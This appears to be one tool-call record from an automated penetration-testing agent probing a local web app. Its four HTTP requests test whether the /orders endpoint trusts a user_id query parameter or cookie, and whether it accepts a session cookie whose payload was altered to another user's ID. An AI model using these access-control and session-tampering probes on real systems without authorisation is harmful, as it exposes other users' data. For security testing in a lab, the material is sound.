# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"orders_userid_query","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":700,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/orders?user_id=10000"},"reason":"测试 /orders 是否接受 user_id 查询参数控制数据范围","tool_name":"do_http_request"},{"identifier":"orders_plain_cookie","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8; user_id=10000"},"max-body-size":700,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/orders"},"reason":"测试普通 user_id cookie 是否被信任","tool_name":"do_http_request"},{"identifier":"orders_tampered_session","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAwMH0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":700,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/orders"},"reason":"用相同签名但篡改 payload 的 session 测试签名校验","tool_name":"do_http_request"},{"identifier":"receipt_with_other_cookie","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8; user_id=10000"},"max-body-size":700,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/order/300123/receipt"},"reason":"对照:回执接口是否受 cookie 影响","tool_name":"do_http_request"}]}
```

